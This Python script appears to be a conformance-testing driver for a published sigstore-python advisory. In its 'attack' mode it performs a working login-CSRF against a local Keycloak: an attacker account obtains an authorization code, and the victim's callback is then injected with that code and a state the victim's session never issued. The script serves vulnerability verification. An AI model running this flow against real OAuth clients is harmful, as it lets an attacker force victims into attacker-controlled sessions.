"""GHSA-hm8f-75xx-w2vr / CVE-2026-24408, sigstore-python: the OAuth state returned in the callback is not
cross-checked with the state the session issued, so the Client proceeds to the token request on a callback
whose state it never issued. Affected 4.1.0 (no state check in Issuer.identity_token), fixed 4.2.0 (adds
`if server.auth_response["state"][0] != server.oauth_session.state: raise OAuth state mismatch`).

One run per call. Starts the MSC Logger StandaloneProxy (User-Agent listener P_UA, Client back-channel
listener P_BACK), drives one scenario of the sigstore identity-token OAuth flow against the case Keycloak
(realm msc-rs-runA10), then checks the capture with the shipped reference-oidc-code-confidential.json.

The sigstore redirect server binds an ephemeral localhost port. We learn it from the URL sigstore passes to
webbrowser.open (which we replace), start a local TCP relay on a fixed port (P_CB) that forwards to that
ephemeral port, and drive the victim's browser through the Logger to that fixed port. The sigstore library
is NOT modified; only webbrowser.open (the "open a browser" step) is replaced by our scripted browser, and
the token request is routed through the Logger by setting the Issuer session's http proxy.

Usage: run_sigstore.py <410|420> <conform|attack> <n>    (env RUNA10_SCRATCH, RUNA10_VENV)
conform: the victim (alice) logs in; callback state == the state the session issued.
attack : the attacker (mallory) obtains a code at the IdP in his own browser (not through the Logger); the
         victim's browser is then sent to the victim's sigstore callback with the attacker's code and a state
         the victim's session did not issue (login CSRF, RFC 6749 s10.12). The capture is the victim browser.
Writes only tags/claims (events.jsonl) and the checker report under the run directory; never tokens or codes."""
import html, json, os, re, socket, subprocess, sys, threading, time, urllib.parse, urllib.request, urllib.error

HERE = os.path.dirname(os.path.abspath(__file__))
S = os.environ['RUNA10_SCRATCH']
VENV = os.environ['RUNA10_VENV']          # e.g. .../venv410
JAR = os.environ['RUNA10_JAR']            # shipped msc-logger-2.jar (read-only)
JAVA = os.path.join(subprocess.run(['/usr/libexec/java_home'], capture_output=True, text=True).stdout.strip(), 'bin', 'java')
MODEL = os.path.join('..', '..', 'models', 'reference-oidc-code-confidential.json')
P_UA, P_BACK, P_CB, P_KC = 12410, 12411, 12404, 12403
REALM = '/realms/msc-rs-runA10'
OIDC = REALM + '/protocol/openid-connect'
KCHOST = f'127.0.0.1:{P_KC}'
ISSUER = f'http://{KCHOST}{REALM}'
SEC = dict(l.strip().split('=', 1) for l in open(os.path.join(S, 'secrets.env')) if '=' in l)

rel, scen, n = sys.argv[1], sys.argv[2], sys.argv[3]
RUN = os.path.join(HERE, 'runs', f'sig-{rel}-{scen}-{n}')
os.makedirs(RUN, exist_ok=True)
LOG = open(os.path.join(RUN, 'driver.log'), 'w')


def config():
    ep = [{'actor': 'AS', 'host': KCHOST, 'path': OIDC + '/auth', 'methods': ['GET']},
          {'actor': 'AS', 'host': KCHOST, 'path': REALM + '/login-actions/authenticate', 'methods': ['POST']},
          {'actor': 'AS', 'host': KCHOST, 'path': OIDC + '/token', 'methods': ['POST']},
          {'actor': 'Client', 'host': f'127.0.0.1:{P_CB}', 'path': '/auth/callback', 'methods': ['GET']},
          {'actor': 'Client', 'host': f'127.0.0.1:{P_CB}', 'path': '/', 'methods': ['GET']}]
    return {'protocol': 'OIDC', 'sessionId': f'sig-{rel}-{scen}-{n}', 'webapp': '', 'eventLog': 'events.jsonl',
            'keepAnomalous': True, 'defaultSource': 'User-Agent',
            'listeners': {str(P_UA): 'User-Agent', str(P_BACK): 'Client'}, 'endpoints': ep,
            'labels': [
                {'label': 'AuthRequest', 'generic': 'Request', 'path': OIDC + '/auth', 'mandatoryParams': ['response_type', 'client_id', 'redirect_uri']},
                {'label': 'AuthResponse', 'generic': 'Response', 'path': REALM + '/login-actions/authenticate', 'requiredParams': ['code']},
                {'label': 'TokenRequest', 'generic': 'Request', 'path': OIDC + '/token', 'mandatoryParams': ['grant_type', 'code']},
                {'label': 'TokenResponse', 'generic': 'Response', 'path': OIDC + '/token', 'mandatoryParams': ['access_token']},
                {'label': 'Callback', 'generic': 'Request', 'path': '/auth/callback', 'mandatoryParams': ['code']},
                {'label': 'LoginInit', 'generic': 'Request', 'path': '/'}],
            'metadata': ['response_type', 'client_id', 'redirect_uri', 'scope', 'state', 'nonce', 'code', 'iss',
                         'session_state', 'grant_type', 'code_challenge', 'code_challenge_method', 'code_verifier',
                         'access_token', 'id_token', 'token_type', 'expires_in', 'error', 'error_description',
                         'Authorization', 'Cache-Control', 'Pragma', 'WWW-Authenticate']}


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a, **k):
        return None


class Browser:
    """A scripted user-agent; routes through the Logger User-Agent listener when through_logger."""
    def __init__(self, through_logger):
        self.jar = {}
        proxy = {'http': f'http://127.0.0.1:{P_UA}'} if through_logger else {}
        self.opener = urllib.request.build_opener(urllib.request.ProxyHandler(proxy), NoRedirect)

    def req(self, url, data=None):
        h = {}
        netloc = urllib.parse.urlparse(url).netloc
        ck = self.jar.get(netloc, {})
        if ck:
            h['Cookie'] = '; '.join(f'{k}={v}' for k, v in ck.items())
        body = urllib.parse.urlencode(data).encode() if data is not None else None
        try:
            resp = self.opener.open(urllib.request.Request(url, data=body, headers=h), timeout=30)
            code, headers, text = resp.status, resp.headers, resp.read().decode('utf-8', 'replace')
        except urllib.error.HTTPError as e:
            code, headers, text = e.code, e.headers, e.read().decode('utf-8', 'replace')
        for sc in headers.get_all('Set-Cookie') or []:
            k, _, v = sc.split(';', 1)[0].partition('=')
            self.jar.setdefault(netloc, {})[k.strip()] = v.strip()
        LOG.write(f'{code} {urllib.parse.urlparse(url).path}' + (' -> ' + headers['Location'][:60] if headers.get('Location') else '') + '\n')
        LOG.flush()
        return code, headers, text

    def authorize(self, authorize_url, user, pw):
        """GET the IdP authorize URL (T1) and log the user in; returns the callback Location."""
        code, h, text = self.req(authorize_url)
        m = re.search(r'<form[^>]*id="kc-form-login"[^>]*action="([^"]+)"', text)
        assert m, 'no login form at authorize endpoint'
        code, h, _ = self.req(html.unescape(m.group(1)), {'username': user, 'password': pw, 'credentialId': ''})
        assert code == 302, f'login status {code}'
        return h['Location']


def relay(listen_port, upstream_port):
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind(('127.0.0.1', listen_port))
    srv.listen(8)

    def handle(c):
        u = socket.create_connection(('127.0.0.1', upstream_port))
        def pump(a, b):
            try:
                while True:
                    d = a.recv(4096)
                    if not d:
                        break
                    b.sendall(d)
            except OSError:
                pass
            finally:
                try: b.shutdown(socket.SHUT_WR)
                except OSError: pass
        threading.Thread(target=pump, args=(c, u), daemon=True).start()
        pump(u, c)
        c.close(); u.close()
    while True:
        try:
            c, _ = srv.accept()
        except OSError:
            break
        threading.Thread(target=handle, args=(c,), daemon=True).start()


def get_authorize_url(ephemeral_port):
    """Fetch '/' of the sigstore redirect server directly; returns the 302 Location (the IdP authorize URL)."""
    op = urllib.request.build_opener(NoRedirect)
    try:
        r = op.open(f'http://localhost:{ephemeral_port}/', timeout=10)
        return r.headers['Location']
    except urllib.error.HTTPError as e:
        return e.headers['Location']


# Pre-compute the attacker's (code, state) for the attack, directly against the IdP (not through the Logger).
attacker_cb = None
if scen == 'attack':
    import base64, hashlib, os as _os
    cv = base64.urlsafe_b64encode(_os.urandom(32)).rstrip(b'=').decode()
    cc = base64.urlsafe_b64encode(hashlib.sha256(cv.encode()).digest()).rstrip(b'=').decode()
    state_a = 'attacker-state-' + base64.urlsafe_b64encode(_os.urandom(6)).rstrip(b'=').decode()
    params = {'response_type': 'code', 'client_id': 'sigstore', 'redirect_uri': f'http://127.0.0.1:{P_CB}/auth/callback',
              'scope': 'openid email', 'state': state_a, 'nonce': 'att-nonce',
              'code_challenge': cc, 'code_challenge_method': 'S256'}
    au = f'{ISSUER}/protocol/openid-connect/auth?' + urllib.parse.urlencode(params)
    att = Browser(False)
    loc = att.authorize(au, SEC['ATTACKER'], SEC['ATTACKER_PW'])
    q = urllib.parse.parse_qs(urllib.parse.urlparse(loc).query)
    attacker_cb = (q['code'][0], q['state'][0])
    LOG.write(f'attacker obtained code (state={attacker_cb[1]})\n'); LOG.flush()


def browser_flow(ephemeral_port):
    authorize_url = get_authorize_url(ephemeral_port)      # victim session's authorize URL (victim state)
    threading.Thread(target=relay, args=(P_CB, ephemeral_port), daemon=True).start()
    time.sleep(0.3)
    victim = Browser(True)
    if scen == 'conform':
        loc = victim.authorize(authorize_url, SEC['VICTIM'], SEC['VICTIM_PW'])   # T1 + login -> callback
        q = urllib.parse.urlparse(loc).query
    else:
        victim.req(authorize_url)                                               # T1 only (victim does not log in)
        q = urllib.parse.urlencode({'code': attacker_cb[0], 'state': attacker_cb[1]})
    # deliver the callback to the victim's sigstore server through the Logger (fixed relay port) -> T3
    victim.req(f'http://127.0.0.1:{P_CB}/auth/callback?{q}')


# --- start the Logger, then run sigstore with webbrowser.open replaced ---
json.dump(config(), open(os.path.join(RUN, 'config.json'), 'w'), indent=1)
proxy = subprocess.Popen([JAVA, '-cp', JAR, 'eu.fbk.msclogger.StandaloneProxy', 'config.json'], cwd=RUN,
                         stdout=open(os.path.join(RUN, 'proxy.log'), 'w'), stderr=subprocess.STDOUT)
try:
    for _ in range(120):
        if all(subprocess.run(['lsof', '-ti', f'tcp:{p}', '-sTCP:LISTEN'], capture_output=True).stdout.strip() for p in (P_UA, P_BACK)):
            break
        time.sleep(0.25)
    else:
        raise SystemExit('logger did not listen')

    code_holder = {}

    def fake_open(url, *a, **k):
        # url is the sigstore redirect server base_uri, e.g. http://localhost:<ephemeral>
        port = urllib.parse.urlparse(url).port
        code_holder['port'] = port
        threading.Thread(target=browser_flow, args=(port,), daemon=True).start()
        return True

    import webbrowser
    webbrowser.open = fake_open
    sys.path.insert(0, os.path.join(VENV, 'lib', f'python{sys.version_info.major}.{sys.version_info.minor}', 'site-packages'))
    from sigstore.oidc import Issuer, IdentityError  # noqa: E402
    issuer = Issuer(ISSUER)                       # discovery happens here, NOT through the Logger
    issuer.session.proxies = {'http': f'http://127.0.0.1:{P_BACK}'}   # token request through the Client listener
    outcome = 'unknown'
    try:
        tok = issuer.identity_token(client_id='sigstore', client_secret=SEC['CLIENT_SECRET'], force_oob=False)
        outcome = 'identity-token-issued'
    except IdentityError as e:
        outcome = 'IdentityError: ' + str(e)
    except Exception as e:
        outcome = type(e).__name__ + ': ' + str(e)
    LOG.write(f'outcome: {outcome}\n'); LOG.flush()
finally:
    time.sleep(1)
    proxy.terminate()
    try:
        proxy.wait(timeout=20)
    except subprocess.TimeoutExpired:
        proxy.kill()
    LOG.close()

# venv python runs the driver, but the Checker needs Java; run it separately
r = subprocess.run([JAVA, '-cp', JAR, 'eu.fbk.msclogger.conformance.Checker', MODEL, 'events.jsonl', '--json', 'checker-report.json'],
                   cwd=RUN, capture_output=True, text=True)
open(os.path.join(RUN, 'checker.txt'), 'w').write(r.stdout + r.stderr)
